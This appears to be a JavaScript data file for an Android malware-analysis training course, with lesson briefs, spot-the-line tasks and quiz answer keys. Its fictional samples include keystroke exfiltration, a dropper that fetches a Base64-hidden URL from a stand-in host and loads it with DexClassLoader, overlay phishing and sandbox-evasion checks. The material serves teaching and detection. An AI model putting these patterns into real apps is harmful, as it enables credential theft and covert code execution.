// Line 7 · Malware Analysis. Loaded by app.js when you open a Line 7 station.
// Every sample here is a short fictional snippet for static reading. Never run real malware outside an isolated lab.
METRO_FILL({
  stations: {
    "m-a11y": {
      brief: `
<p>An <b>Accessibility Service</b> exists to help users with disabilities: it can read what's on screen and act for the user. That is exactly why banking trojans want it: once the user enables it, the malware can <b>read every screen, log what is typed, and tap buttons by itself</b>, including the ones that grant it more permissions.</p>
<pre>&lt;service android:name=".HelperService"
    android:permission="android.permission.BIND_ACCESSIBILITY_SERVICE" android:exported="false"&gt;
  &lt;intent-filter&gt;&lt;action android:name="android.accessibilityservice.AccessibilityService"/&gt;&lt;/intent-filter&gt;
  &lt;meta-data android:name="android.accessibilityservice" android:resource="@xml/a11y"/&gt;
&lt;/service&gt;
&lt;!-- res/xml/a11y.xml --&gt;
&lt;accessibility-service android:accessibilityEventTypes="typeAllMask"
    android:canRetrieveWindowContent="true" android:canPerformGestures="true" … /&gt;</pre>
<table class="t">
<tr><th>In the code</th><th>What it lets malware do</th></tr>
<tr><td><code>onAccessibilityEvent</code> with <code>TYPE_VIEW_TEXT_CHANGED</code></td><td>Keylogging: every character typed into other apps</td></tr>
<tr><td><code>getRootInActiveWindow()</code></td><td>Read the screen (balances, one-time codes)</td></tr>
<tr><td><code>performAction(ACTION_CLICK)</code>, <code>dispatchGesture</code></td><td>Tap "Allow" or "Confirm transfer" by itself</td></tr>
<tr><td><code>performGlobalAction(GLOBAL_ACTION_BACK)</code></td><td>Block the user from opening Settings to remove it</td></tr>
</table>
<pre>$ adb shell settings get secure enabled_accessibility_services     # which services are on right now
com.example.torchlight/.HelperService</pre>
<div class="callout key"><b>Key idea:</b> the permission isn't granted at install. The malware must <b>talk the user into</b> enabling it, usually with a fake "enable this to continue" screen. A flashlight or PDF app asking for accessibility is a red flag.</div>
<div class="callout ride"><b>Ride it (your emulator, 15 minutes, safe):</b> on your practice emulator, run <code>adb shell dumpsys package | grep -B2 BIND_ACCESSIBILITY_SERVICE</code> to see which installed apps declare an accessibility service. For each one, decide whether its job explains the need.</div>
<p class="src">Read more: <a href="https://attack.mitre.org/techniques/T1417/" target="_blank" rel="noopener">MITRE ATT&amp;CK Mobile T1417 (Input Capture)</a> · <a href="https://developer.android.com/guide/topics/ui/accessibility/service" target="_blank" rel="noopener">Android: accessibility services</a></p>`,
      tasks: [
        {
          type: "spot",
          prompt: "A fictional \"Torchlight\" flashlight app. <b>Tap the 2 lines that make it a likely banking trojan.</b>",
          file: "HelperService.java (jadx)",
          lines: [
            "public void onAccessibilityEvent(AccessibilityEvent e) {",
            "    String pkg = String.valueOf(e.getPackageName());",
            "    if (e.getEventType() == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED && TARGETS.contains(pkg)) {",
            "        Uplink.send(pkg, e.getText().toString());",
            "    }",
            "    AccessibilityNodeInfo n = findButton(getRootInActiveWindow(), \"Allow\");",
            "    if (n != null) n.performAction(AccessibilityNodeInfo.ACTION_CLICK);",
            "}",
          ],
          bugs: {
            3: "<b>Keylogging:</b> text typed in target apps (a list of banking packages) is sent to the attacker.",
            6: "<b>Auto-clicking \"Allow\":</b> the malware grants itself permissions without the user tapping anything.",
          },
          notes: {
            1: "Reading the package name is normal for any accessibility service.",
            5: "Searching the screen is something real assistive apps do. What makes it malicious is the next line.",
          },
          e: "For a flashlight, both behaviours are unjustifiable. The combination of keylogging and self-granting is the classic banking-trojan pattern.",
        },
        { type: "mcq", id: "m-a11y.1" },
        { type: "mcq", id: "m-a11y.2" },
        { type: "mcq", id: "m-a11y.3" },
        { type: "mcq", id: "m10" },
      ],
    },

    "m-overlay": {
      brief: `
<p>An <b>overlay</b> is a window drawn on top of other apps. With <code>SYSTEM_ALERT_WINDOW</code> ("display over other apps"), malware waits until the bank app opens, then covers it with a <b>pixel-perfect fake login</b>. The user types into the attacker's window.</p>
<pre>WindowManager.LayoutParams lp = new WindowManager.LayoutParams(
    MATCH_PARENT, MATCH_PARENT,
    WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY,     // API 26+ overlay type
    0, PixelFormat.TRANSLUCENT);
wm.addView(fakeLoginView, lp);</pre>
<p><b>Tapjacking</b> is the reverse trick: a transparent or misleading overlay makes the user tap a button underneath without knowing it.</p>
<h3>How apps defend themselves</h3>
<table class="t">
<tr><th>Defence</th><th>Effect</th></tr>
<tr><td><code>android:filterTouchesWhenObscured="true"</code> or <code>setFilterTouchesWhenObscured(true)</code></td><td>Ignore taps when another window covers the view</td></tr>
<tr><td>Check <code>MotionEvent.FLAG_WINDOW_IS_OBSCURED</code></td><td>Detect partly covered touches</td></tr>
<tr><td><code>setHideOverlayWindows(true)</code> (Android 12+, needs HIDE_OVERLAY_WINDOWS)</td><td>Hide other apps' overlays while this window is shown</td></tr>
</table>
<div class="callout key"><b>Key idea:</b> overlay attacks need two things: knowing <b>when</b> the target app is in front (accessibility, or usage-stats permissions) and <b>drawing</b> over it (SYSTEM_ALERT_WINDOW). That's why the two permissions often appear together in malware.</div>
<div class="callout ride"><b>Ride it (your emulator, 10 minutes, safe):</b> run <code>adb shell appops get &lt;pkg&gt; SYSTEM_ALERT_WINDOW</code> for each third-party app to see which may draw over others. Then check whether your own sensitive screens would ignore obscured touches (search jadx for <code>filterTouchesWhenObscured</code>).</div>
<p class="src">Read more: MASTG-TEST-0035 (Testing for Overlay Attacks) · <a href="https://developer.android.com/privacy-and-security/risks/tapjacking" target="_blank" rel="noopener">Android: tapjacking</a></p>`,
      tasks: [
        {
          type: "spot",
          prompt: "A fictional malware service. <b>Tap the 2 lines that, together, carry out an overlay attack.</b>",
          file: "Watcher.java (jadx)",
          lines: [
            "void onTick() {",
            "    String top = foregroundPackage();",
            "    if (BANKS.containsKey(top) && !shown) {",
            "        View v = Phish.build(this, BANKS.get(top));",
            "        wm.addView(v, overlayParams(TYPE_APPLICATION_OVERLAY));",
            "        shown = true;",
            "    }",
            "}",
          ],
          bugs: {
            1: "<b>Watching which app is in front</b> (via accessibility or usage stats). This tells it WHEN to strike.",
            4: "<b>Drawing a full-screen fake login over the bank app</b>, using SYSTEM_ALERT_WINDOW.",
          },
          notes: {
            2: "A lookup in its target list. That's what makes the attack targeted, but the action is on the next lines.",
            3: "Building the fake view is preparation. Adding it to the window manager is the attack.",
          },
          e: "Know when (the foreground app), then draw over it (an overlay). Defences: hide overlays and filter obscured touches on sensitive screens.",
        },
        { type: "mcq", id: "m-overlay.1" },
        { type: "mcq", id: "m-overlay.2" },
        { type: "mcq", id: "m-overlay.3" },
        { type: "mcq", id: "m3" },
      ],
    },

    "m-dropper": {
      brief: `
<p>A <b>dropper</b> looks harmless in review, because the bad code isn't in the APK yet. After install, it <b>downloads</b> a payload and <b>loads it at runtime</b>.</p>
<pre>File dex = download("https://cdn.torchlight.example/u/patch.dat", getCodeCacheDir());
DexClassLoader cl = new DexClassLoader(dex.getPath(), getCodeCacheDir().getPath(), null, getClassLoader());
Class&lt;?&gt; p = cl.loadClass("x.Core");
p.getMethod("start", Context.class).invoke(null, this);</pre>
<table class="t">
<tr><th>Signal</th><th>Where you see it</th></tr>
<tr><td><code>DexClassLoader</code>, <code>PathClassLoader</code>, <code>InMemoryDexClassLoader</code> (API 26+)</td><td>jadx, smali</td></tr>
<tr><td>Files with odd extensions (<code>.dat</code>, <code>.bin</code>) that start with <code>dex\\n035</code> or <code>PK</code></td><td><code>file</code>, <code>head -c 8 | od -c</code></td></tr>
<tr><td><code>REQUEST_INSTALL_PACKAGES</code>, <code>PackageInstaller</code> sessions</td><td>Manifest, code: it installs a second APK</td></tr>
<tr><td>Encrypted assets plus a decrypt routine before loading</td><td>assets/ and the crypto calls</td></tr>
</table>
<pre>$ file assets/blob.dat
assets/blob.dat: Dalvik dex file version 035
$ head -c 8 assets/blob2.dat | od -c
0000000   P   K 003 004 024  \\0  \\b  \\0              ← a ZIP (APK or JAR) in disguise</pre>
<div class="callout key"><b>Key idea:</b> dynamic code loading is not always malware (plugins, some SDKs use it). The red flags are a <b>remote source</b>, <b>no integrity check</b>, <b>hidden or encrypted names</b>, and loading right after install.</div>
<div class="callout ride"><b>Ride it (UnCrackable Level 3 or any app, 10 minutes, safe):</b> grep jadx output for <code>DexClassLoader|InMemoryDexClassLoader|loadClass</code>, and run <code>file</code> on everything in <code>assets/</code> and <code>res/raw/</code>. Write down anything that is really code.</div>
<p class="src">Read more: <a href="https://attack.mitre.org/techniques/T1407/" target="_blank" rel="noopener">MITRE ATT&amp;CK Mobile T1407 (Download New Code at Runtime)</a> · MASTG-TEST-0047 (File Integrity Checks)</p>`,
      tasks: [
        {
          type: "spot",
          prompt: "A fictional sample. <b>Tap the 2 lines that make it a dropper.</b>",
          file: "Updater.java (jadx)",
          lines: [
            "void run() throws Exception {",
            "    URL u = new URL(new String(Base64.decode(\"aHR0cHM6Ly9jZG4udG9yY2hsaWdodC5leGFtcGxlL3UvcGF0Y2guZGF0\", 0)));",
            "    File f = new File(getCodeCacheDir(), \"p.dat\");",
            "    copy(u.openStream(), new FileOutputStream(f));",
            "    DexClassLoader cl = new DexClassLoader(f.getPath(), getCodeCacheDir().getPath(), null, getClassLoader());",
            "    cl.loadClass(\"x.Core\").getMethod(\"start\", Context.class).invoke(null, this);",
            "}",
          ],
          bugs: {
            3: "<b>It downloads a file from a hidden URL</b> (the Base64 decodes to <code>https://cdn.torchlight.example/u/patch.dat</code>) with no signature check.",
            4: "<b>It loads the downloaded file as code</b> and runs it, so behaviour can change after any store review.",
          },
          notes: {
            1: "Hiding the URL in Base64 is suspicious, but the line itself only builds a URL. Decode it: it is the source of the payload.",
            2: "Choosing a cache file is harmless on its own.",
            5: "This runs the payload, but it's the consequence of loading untrusted code on line 5.",
          },
          e: "Download plus load equals a dropper. Decode the hidden URL: it is an IOC.",
        },
        { type: "mcq", id: "m-dropper.1" },
        { type: "mcq", id: "m-dropper.2" },
        { type: "mcq", id: "m-dropper.3" },
        { type: "mcq", id: "m4" },
      ],
    },
  },

  questions: [
    {
      id: "m-a11y.1", d: "malware",
      q: "A PDF reader asks the user to enable its accessibility service \"to read documents faster\". Its config has `canRetrieveWindowContent=\"true\"` and listens to `typeAllMask`. What is the MOST likely purpose?",
      o: [
        "Faster page rendering, by letting the GPU draw pages before the user scrolls to them",
        "Reading and controlling other apps",
        "Saving battery by pausing other apps",
        "Required for opening PDFs on Android 9",
      ],
      a: 1,
      x: [
        "Rendering doesn't need accessibility.",
        "Correct. Content retrieval plus all event types gives a full view of other apps. That's the banking-trojan toolkit.",
        "Accessibility can't pause apps, and that isn't its purpose.",
        "Factually wrong. PDFs need no special service.",
      ],
      e: "Ask: does this app's job need to read other apps' screens? For a PDF reader, no.",
    },
    {
      id: "m-a11y.2", d: "malware", k: "text",
      q: "Type the full adb shell command (starting with `settings`) that shows which accessibility services are currently ENABLED on the device.",
      cmd: true,
      ans: ["settings get secure enabled_accessibility_services"],
      e: "`adb shell settings get secure enabled_accessibility_services` lists the enabled services as `package/.Service`, separated by colons. `null` means none.",
    },
    {
      id: "m-a11y.3", d: "malware", k: "two",
      q: "Which TWO accessibility API uses are the STRONGEST signs of abuse in a non-assistive app?",
      o: [
        "Reading `TYPE_VIEW_TEXT_CHANGED` events from other packages",
        "Declaring `BIND_ACCESSIBILITY_SERVICE` on the service",
        "Performing `ACTION_CLICK` on buttons labelled \"Allow\" or \"Install\"",
        "Setting a feedback type in the config file",
      ],
      a: [0, 2],
      x: [
        "Correct. That's keylogging.",
        "Required for every accessibility service. On its own it proves nothing.",
        "Correct. Self-granting permissions or installing payloads without the user.",
        "Normal configuration.",
      ],
      e: "Required boilerplate isn't evidence. What the service DOES with events is.",
    },
    {
      id: "m-overlay.1", d: "malware",
      q: "A user enters bank credentials into what looks like the bank app, but the password goes to a server in another country. The device has an app with SYSTEM_ALERT_WINDOW. What attack is MOST likely?",
      o: [
        "A man-in-the-middle on the bank's TLS connection from the same Wi-Fi network",
        "An overlay attack: a fake login on top",
        "SQL injection in the bank's login API",
        "The bank app's network_security_config allows cleartext",
      ],
      a: 1,
      x: [
        "Possible in theory, but the overlay permission points straight at a local UI attack.",
        "Correct. SYSTEM_ALERT_WINDOW lets it draw a fake login on top of the real app.",
        "That's a server attack and wouldn't send credentials elsewhere.",
        "True but unrelated to the evidence here.",
      ],
      e: "Credentials stolen \"from inside the app\" plus overlay permission means an overlay attack.",
    },
    {
      id: "m-overlay.2", d: "malware",
      q: "Which code change BEST protects an app's \"Confirm payment\" button against tapjacking?",
      o: [
        "Make the button bigger",
        "Ask for SYSTEM_ALERT_WINDOW yourself, so that no other app on the phone can use it",
        "Set `filterTouchesWhenObscured=\"true\"`",
        "Disable screenshots with FLAG_SECURE",
      ],
      a: 2,
      x: [
        "Size doesn't stop a hidden overlay.",
        "Permissions aren't exclusive. Other apps can still hold it.",
        "Correct. Touches that arrive through another window are dropped.",
        "FLAG_SECURE blocks screenshots and screen recording, not overlays.",
      ],
      e: "Filter obscured touches on sensitive controls (MASTG-TEST-0035).",
    },
    {
      id: "m-overlay.3", d: "malware", k: "text", ci: true,
      q: "Type the Android permission name (full constant) that lets an app draw windows over other apps.",
      ans: ["android.permission.SYSTEM_ALERT_WINDOW", "SYSTEM_ALERT_WINDOW"],
      e: "`android.permission.SYSTEM_ALERT_WINDOW`, called \"Display over other apps\" in Settings. The user must grant it in a special settings screen.",
    },
    {
      id: "m-dropper.1", d: "malware",
      q: "A wallpaper app passed review. A week later it starts stealing SMS. jadx shows `DexClassLoader` loading `getCodeCacheDir()/p.dat`, downloaded from a Base64-hidden URL. What is the PRIMARY technique?",
      o: [
        "Repackaging: someone re-signed the app",
        "Root exploitation through a kernel bug",
        "Download of new code at runtime (dropper)",
        "SMS permission granted by the store review",
      ],
      a: 2,
      x: [
        "Nothing points to re-signing. The behaviour comes from downloaded code.",
        "Nothing in the evidence involves root.",
        "Correct. The malicious code arrives after review, and DexClassLoader runs it (ATT&CK T1407).",
        "Stores don't grant permissions. And the question is how the code got there.",
      ],
      e: "Code that wasn't in the reviewed APK arrived by download and dynamic loading.",
    },
    {
      id: "m-dropper.2", d: "malware", k: "text", ci: true,
      q: "A sample hides its payload URL as below. Decode it and type the HOSTNAME only.",
      code: "String u = new String(Base64.decode(\"aHR0cHM6Ly9jZG4udG9yY2hsaWdodC5leGFtcGxlL3UvcGF0Y2guZGF0\", 0));",
      ans: ["cdn.torchlight.example"],
      e: "`echo 'aHR0cHM6Ly9jZG4udG9yY2hsaWdodC5leGFtcGxlL3UvcGF0Y2guZGF0' | base64 -d` gives `https://cdn.torchlight.example/u/patch.dat`. The host is an IOC for blocking and hunting.",
    },
    {
      id: "m-dropper.3", d: "malware",
      q: "`assets/font.ttf` in a suspicious APK is 400 KB. `file` says \"Dalvik dex file version 035\". What does that tell you?",
      o: [
        "The font is corrupted",
        "`file` is wrong about fonts",
        "Fonts are always compiled into dex files on Android to make them load faster",
        "It's hidden code with a fake extension",
      ],
      a: 3,
      x: [
        "A corrupted font wouldn't have a valid dex header.",
        "`file` reads magic bytes, so it isn't fooled by names.",
        "False. Fonts are TTF or OTF files.",
        "Correct. A dex file disguised as a font is a classic way to smuggle a payload. Look for the loader.",
      ],
      e: "Trust magic bytes, not file extensions.",
    },
  ],
});

// ─────────────── Reflection Row (optional) · Persistence Park · Sandbox Sidings (optional) · IOC Junction ───────────────
METRO_FILL({
  stations: {
    "m-reflect": {
      brief: `
<p>To dodge static scanners, malware avoids naming dangerous classes directly. It builds the names as strings at runtime and calls them through <b>reflection</b>. In smali, that looks like a chain of <code>Class.forName</code>, <code>getMethod</code> and <code>Method.invoke</code>.</p>
<pre>const-string v0, "ZGFsdmlrLnN5c3RlbS5EZXhDbGFzc0xvYWRlcg=="
invoke-static {v0}, Lx/s;->d(Ljava/lang/String;)Ljava/lang/String;          # decode → "dalvik.system.DexClassLoader"
move-result-object v0
invoke-static {v0}, Ljava/lang/Class;->forName(Ljava/lang/String;)Ljava/lang/Class;
move-result-object v1                                                      # v1 = the DexClassLoader class
const-string v2, "loadClass"
…
invoke-virtual {v3, v4, v5}, Ljava/lang/reflect/Method;->invoke(Ljava/lang/Object;[Ljava/lang/Object;)Ljava/lang/Object;</pre>
<pre>$ grep -rln "Ljava/lang/reflect/Method;->invoke" sample_smali/smali/ | head
sample_smali/smali/x/a.smali
$ echo 'ZGFsdmlrLnN5c3RlbS5EZXhDbGFzc0xvYWRlcg==' | base64 -d; echo
dalvik.system.DexClassLoader</pre>
<h3>Command and control (C2)</h3>
<p>Once loaded, the payload talks to its operator. Common channels: HTTP(S) polling of a <b>C2</b> server, push messages through Firebase Cloud Messaging, or <b>SMS commands</b> (a receiver for <code>SMS_RECEIVED</code> that looks for a keyword). Typical commands: upload SMS or contacts, show an overlay for a bank, forward calls, uninstall itself.</p>
<div class="callout key"><b>Key idea:</b> reflection plus encoded strings is a signal, not proof: some legitimate libraries use reflection too. Decode the strings. If they spell DexClassLoader, SmsManager or Runtime.exec, it's what it looks like.</div>
<div class="callout tip"><b>Exam tip:</b> when the static trail goes cold in reflection, a Frida hook on <code>java.lang.Class.forName</code> or <code>java.lang.reflect.Method.invoke</code> prints every hidden call, without decoding anything by hand.</div>
<div class="callout ride"><b>Ride it (any practice app, 15 minutes, safe):</b> decode an app with apktool, then <code>grep -rn "Ljava/lang/Class;->forName" | head</code>. For each hit, find the <code>const-string</code> that feeds it. Which classes is the app looking up by name?</div>
<p class="src">Read more: <a href="https://attack.mitre.org/techniques/T1406/" target="_blank" rel="noopener">MITRE ATT&amp;CK Mobile T1406 (Obfuscated Files or Information)</a> · <a href="https://attack.mitre.org/matrices/mobile/" target="_blank" rel="noopener">ATT&amp;CK Mobile matrix</a></p>`,
      tasks: [
        {
          type: "spot",
          prompt: "Fictional malware smali. <b>Tap the 2 lines where the hidden class is resolved and the hidden method is run.</b>",
          file: "a.smali",
          lines: [
            "const-string v0, \"ZGFsdmlrLnN5c3RlbS5EZXhDbGFzc0xvYWRlcg==\"",
            "invoke-static {v0}, Lx/s;->d(Ljava/lang/String;)Ljava/lang/String;",
            "move-result-object v0",
            "invoke-static {v0}, Ljava/lang/Class;->forName(Ljava/lang/String;)Ljava/lang/Class;",
            "move-result-object v1",
            "const-string v2, \"loadClass\"",
            "invoke-virtual {v3, v4, v5}, Ljava/lang/reflect/Method;->invoke(Ljava/lang/Object;[Ljava/lang/Object;)Ljava/lang/Object;",
          ],
          bugs: {
            3: "<b><code>Class.forName</code> turns the decoded string into a class</b>, here <code>dalvik.system.DexClassLoader</code>.",
            6: "<b><code>Method.invoke</code> runs the hidden method</b> (loadClass) without naming it anywhere a scanner would look.",
          },
          notes: {
            0: "An encoded string. It's the input, so decode it to learn what's being looked up.",
            1: "The app's own decoder (<code>x.s.d</code>). Hook it with Frida to see every hidden string at once.",
            5: "A method name as plain text. A helpful clue, but not the action.",
          },
          e: "Decode, then forName, then getMethod, then invoke: reflection's four steps. Hooking forName or invoke at runtime reveals the whole chain.",
        },
        { type: "mcq", id: "m-reflect.1" },
        { type: "mcq", id: "m-reflect.2" },
        { type: "mcq", id: "m-reflect.3" },
      ],
    },

    "m-persist": {
      brief: `
<p>Malware wants to <b>keep running</b> and <b>stay installed</b>. Android gives it several hooks:</p>
<table class="t">
<tr><th>Technique</th><th>How to spot it</th></tr>
<tr><td>Start at boot</td><td><code>RECEIVE_BOOT_COMPLETED</code> + a receiver for <code>android.intent.action.BOOT_COMPLETED</code></td></tr>
<tr><td>Stay alive</td><td>A foreground service with a vague notification, <code>REQUEST_IGNORE_BATTERY_OPTIMIZATIONS</code>, WorkManager/JobScheduler jobs</td></tr>
<tr><td>Hide</td><td><code>setComponentEnabledSetting(launcher, COMPONENT_ENABLED_STATE_DISABLED, …)</code>: the icon disappears</td></tr>
<tr><td>Resist removal</td><td><b>Device Admin</b> (<code>BIND_DEVICE_ADMIN</code>, a <code>device-admin</code> XML policy), plus accessibility to press BACK on the uninstall screen</td></tr>
</table>
<pre>$ adb shell dumpsys package com.example.torchlight | grep -A3 "BOOT_COMPLETED"
      android.intent.action.BOOT_COMPLETED:
        8c1f2e0 com.example.torchlight/.StartReceiver filter 3a9d17b
$ adb shell dumpsys device_policy | grep -i "admin"
    Enabled Device Admins (User 0, provisioningState: 0):
      com.example.torchlight/.LockAdmin:</pre>
<div class="callout key"><b>Key idea:</b> one item alone is normal (alarm apps start at boot, MDM apps are device admins). The <b>combination</b> in an app whose job doesn't need it is the indicator: boot receiver + hidden icon + device admin + SMS permissions.</div>
<div class="callout ride"><b>Ride it (your emulator, 10 minutes, safe):</b> list every installed app that receives BOOT_COMPLETED: <code>adb shell dumpsys package | grep -B5 BOOT_COMPLETED | grep -oE "[a-z0-9_.]+/[A-Za-z0-9_.]+" | sort -u</code>. Which ones have a reason to start at boot?</div>
<p class="src">Read more: <a href="https://attack.mitre.org/techniques/T1624/001/" target="_blank" rel="noopener">ATT&amp;CK Mobile T1624.001 (Broadcast Receivers)</a> · <a href="https://attack.mitre.org/techniques/T1628/001/" target="_blank" rel="noopener">T1628.001 (Suppress Application Icon)</a> · <a href="https://attack.mitre.org/techniques/T1626/001/" target="_blank" rel="noopener">T1626.001 (Device Administrator Permissions)</a></p>`,
      tasks: [
        {
          type: "spot",
          prompt: "Torchlight's first-run code. <b>Tap the 2 lines that are persistence or hiding tricks.</b>",
          file: "FirstRun.java (jadx)",
          lines: [
            "void onFirstRun() {",
            "    prefs.edit().putBoolean(\"done\", true).apply();",
            "    getPackageManager().setComponentEnabledSetting(",
            "        new ComponentName(this, LauncherAlias.class),",
            "        PackageManager.COMPONENT_ENABLED_STATE_DISABLED, PackageManager.DONT_KILL_APP);",
            "    Intent i = new Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN);",
            "    i.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, new ComponentName(this, LockAdmin.class));",
            "    startActivity(i);",
            "}",
          ],
          bugs: {
            4: "<b>Disables the launcher entry</b>: the icon vanishes, so the user can't easily find or open the app (T1628.001).",
            5: "<b>Asks to become a Device Admin</b>, which blocks normal uninstall until admin rights are removed (T1626.001).",
          },
          notes: {
            1: "Saving a first-run flag is normal.",
            7: "This only shows the request screen built on the lines above.",
          },
          e: "Hide the icon, then demand device admin: a flashlight doesn't need either.",
        },
        { type: "mcq", id: "m-persist.1" },
        { type: "mcq", id: "m-persist.2" },
        { type: "mcq", id: "m-persist.3" },
        { type: "mcq", id: "m2" },
      ],
    },

    "m-evade": {
      brief: `
<p>Malware knows analysts run it in emulators and automated sandboxes, which usually run each sample for a few minutes. So it <b>checks where it is</b> and <b>waits</b>, staying quiet until the coast looks clear.</p>
<table class="t">
<tr><th>Check</th><th>Why it works against sandboxes</th></tr>
<tr><td>Uptime: <code>SystemClock.elapsedRealtime() &lt; 10 min</code></td><td>Sandboxes boot fresh for every sample</td></tr>
<tr><td>Delay: only act on the 3rd launch, or after 24 hours</td><td>Sandboxes run each sample once, briefly</td></tr>
<tr><td>Sensors: the accelerometer never changes</td><td>Emulators report fixed or zero values</td></tr>
<tr><td>User activity: at least N real taps, contacts or photos present</td><td>Automated runs have empty phones and no human</td></tr>
<tr><td>Emulator props: <code>ro.kernel.qemu</code>, "generic" fingerprint, a SIM country</td><td>Same signals as anti-emulator RASP (Repack Junction)</td></tr>
</table>
<p>On iOS, the reported patterns differ: abuse of enterprise or developer certificates to sideload, <b>Keychain exfiltration</b> by apps sharing an access group, and, on jailbroken phones, <b>process injection</b> with tweak frameworks that load code into other apps.</p>
<div class="callout key"><b>Key idea:</b> evasion code proves <b>intent</b>. A legitimate app has no reason to check whether the accelerometer is perfectly still before it starts syncing.</div>
<div class="callout tip"><b>Exam tip:</b> to analyse an evasive sample, use the same moves as Root Bypass: hook the check (<code>elapsedRealtime</code>, the sensor reader, the launch counter) so the malware thinks it's on a real, long-used phone.</div>
<div class="callout ride"><b>Ride it (your emulator, 10 minutes, safe):</b> write a 3-line Frida script that makes <code>android.os.SystemClock.elapsedRealtime</code> return 3 days in milliseconds, and log every call. Run it against any practice app: which ones read uptime?</div>
<p class="src">Read more: <a href="https://attack.mitre.org/techniques/T1633/001/" target="_blank" rel="noopener">ATT&amp;CK Mobile T1633.001 (Virtualization/Sandbox Evasion: System Checks)</a> · MASTG-TEST-0049 (Emulator Detection)</p>`,
      tasks: [
        {
          type: "spot",
          prompt: "A fictional sample's start-up gate. <b>Tap the 3 sandbox-evasion checks.</b>",
          file: "Gate.java (jadx)",
          lines: [
            "boolean safeToRun() {",
            "    if (SystemClock.elapsedRealtime() < 15 * 60 * 1000) return false;",
            "    if (prefs.getInt(\"launches\", 0) < 3) return false;",
            "    float[] a = lastAccel();",
            "    if (a[0] == 0f && a[1] == 0f && a[2] == 0f) return false;",
            "    return true;",
            "}",
          ],
          bugs: {
            1: "<b>Uptime under 15 minutes</b> looks like a freshly booted sandbox, so it stays quiet.",
            2: "<b>Fewer than 3 launches</b>: an automated run opens it once, so it waits for a real user.",
            4: "<b>A perfectly still accelerometer</b>: real phones jitter, emulators don't.",
          },
          notes: {
            3: "Reading the sensor is preparation. The decision is on the next line.",
            5: "Only reached when every check says \"real device\".",
          },
          e: "Three checks, each aimed at a different sandbox weakness. Hook them all to make the sample show its real behaviour.",
        },
        { type: "mcq", id: "m-evade.1" },
        { type: "mcq", id: "m-evade.2" },
        { type: "mcq", id: "m-evade.3" },
      ],
    },

    "m-ioc": {
      brief: `
<p><b>Indicators of compromise</b> (IOCs) are the facts others can use to <b>find and block</b> the same malware: hashes, names, certificates, hosts. Your job is to extract them <b>exactly</b>.</p>
<pre>$ sha256sum torchlight.apk
c7e1a0f49b3d2856e04a9f1b7c3d58e2a6f09b14d7e3c5a81f2b6d09e4a7c3f1  torchlight.apk
$ aapt dump badging torchlight.apk | head -1
package: name='com.example.torchlight' versionCode='7' versionName='1.0.7' …
$ apksigner verify --print-certs torchlight.apk | grep SHA-256
Signer #1 certificate SHA-256 digest: 4b8e0c2d9f1a7e36b5c40d8f2e19a6b3c7d05e4f81a2b9c6d3e07f5a1b4c8d2e9
$ grep -rhoE "https?://[A-Za-z0-9.-]+" torchlight_src/ | sort -u
https://cdn.torchlight.example
https://gate.torchlight.example</pre>
<table class="t">
<tr><th>Good IOC</th><th>Why</th></tr>
<tr><td>APK SHA-256</td><td>Exact match for this build</td></tr>
<tr><td>Signing-certificate SHA-256</td><td>Links <b>every</b> build signed by the same actor</td></tr>
<tr><td>Package name, component names</td><td>Easy to search on devices (but easy to change)</td></tr>
<tr><td>C2 hosts and IPs, URL paths</td><td>Network blocking and log hunting</td></tr>
<tr><td>Dropped file names, paths</td><td>Device forensics</td></tr>
</table>
<p><b>Weak IOCs</b> are things every app shares (<code>INTERNET</code> permission, <code>com.google.android.gms</code> classes, the Android version).</p>
<div class="callout key"><b>Key idea:</b> an IOC must be <b>specific</b> (it doesn't match good apps) and <b>exact</b> (copied, not retyped). Report the evidence for each one.</div>
<div class="callout tip"><b>Next stop:</b> this is an interchange with <b>Reporting</b>, where IOCs and findings become a report that scores points.</div>
<div class="callout ride"><b>Ride it (a practice app as a stand-in, 15 minutes, safe):</b> treat InsecureBankv2 as if it were a sample. Produce its IOC sheet: APK SHA-256, package, signing-cert SHA-256, every host in its code, and its exported components.</div>
<p class="src">Read more: <a href="https://attack.mitre.org/matrices/mobile/" target="_blank" rel="noopener">MITRE ATT&amp;CK Mobile</a> · <a href="https://developer.android.com/tools/apksigner" target="_blank" rel="noopener">apksigner</a></p>`,
      tasks: [
        {
          type: "match",
          prompt: "Match each command to the IOC it gives you.",
          pairs: [
            ["sha256sum app.apk", "Hash of this exact build"],
            ["apksigner verify --print-certs app.apk", "Signing-certificate fingerprint"],
            ["aapt dump badging app.apk", "Package name and version"],
            ["grep -rhoE \"https?://…\" src/", "C2 and download hosts"],
            ["dumpsys package <pkg>", "Receivers, services and permissions on the device"],
          ],
          e: "Five commands give you a solid IOC sheet. Save the output on your host as you go.",
        },
        { type: "mcq", id: "m-ioc.1" },
        { type: "mcq", id: "m-ioc.2" },
        { type: "mcq", id: "m-ioc.3" },
        { type: "mcq", id: "m8" },
      ],
    },
  },

  questions: [
    {
      id: "m-reflect.1", d: "malware",
      q: "A sample's smali has no reference to `DexClassLoader`, yet it loads code at runtime. Which pattern is MOST likely hiding it?",
      o: [
        "It uses a different programming language that Android can also run, so no dex class loader is needed",
        "The class is in a library that jadx skips",
        "Android loads code automatically from any downloaded file",
        "Decoded names passed to `Class.forName` and `Method.invoke`",
      ],
      a: 3,
      x: [
        "The dex code still has to call some class loader, whatever language it was written in.",
        "jadx shows libraries too. And the name would still appear in smali.",
        "False. Android never runs downloaded files on its own.",
        "Correct. Reflection with decoded names keeps the class name out of the static text.",
      ],
      e: "No direct reference doesn't mean no use. Look for forName, getMethod and invoke.",
    },
    {
      id: "m-reflect.2", d: "malware", k: "text",
      q: "Decode this string from a sample's smali and type the class name it resolves.",
      code: "const-string v0, \"YW5kcm9pZC50ZWxlcGhvbnkuU21zTWFuYWdlcg==\"",
      ans: ["android.telephony.SmsManager"],
      e: "`echo 'YW5kcm9pZC50ZWxlcGhvbnkuU21zTWFuYWdlcg==' | base64 -d` gives `android.telephony.SmsManager`: the sample sends SMS through reflection. Class names are case-sensitive.",
    },
    {
      id: "m-reflect.3", d: "malware", k: "two",
      q: "Which TWO are common command-and-control (C2) channels for Android malware?",
      o: [
        "HTTP(S) polling of an attacker server",
        "Reading commands from the app's own `strings.xml`",
        "SMS messages containing keywords, caught by an `SMS_RECEIVED` receiver",
        "The Android Keystore",
      ],
      a: [0, 2],
      x: [
        "Correct. The most common channel.",
        "Static resources can't change after install, so they can't carry new commands.",
        "Correct. This works even without internet.",
        "The Keystore stores keys. It isn't a communication channel.",
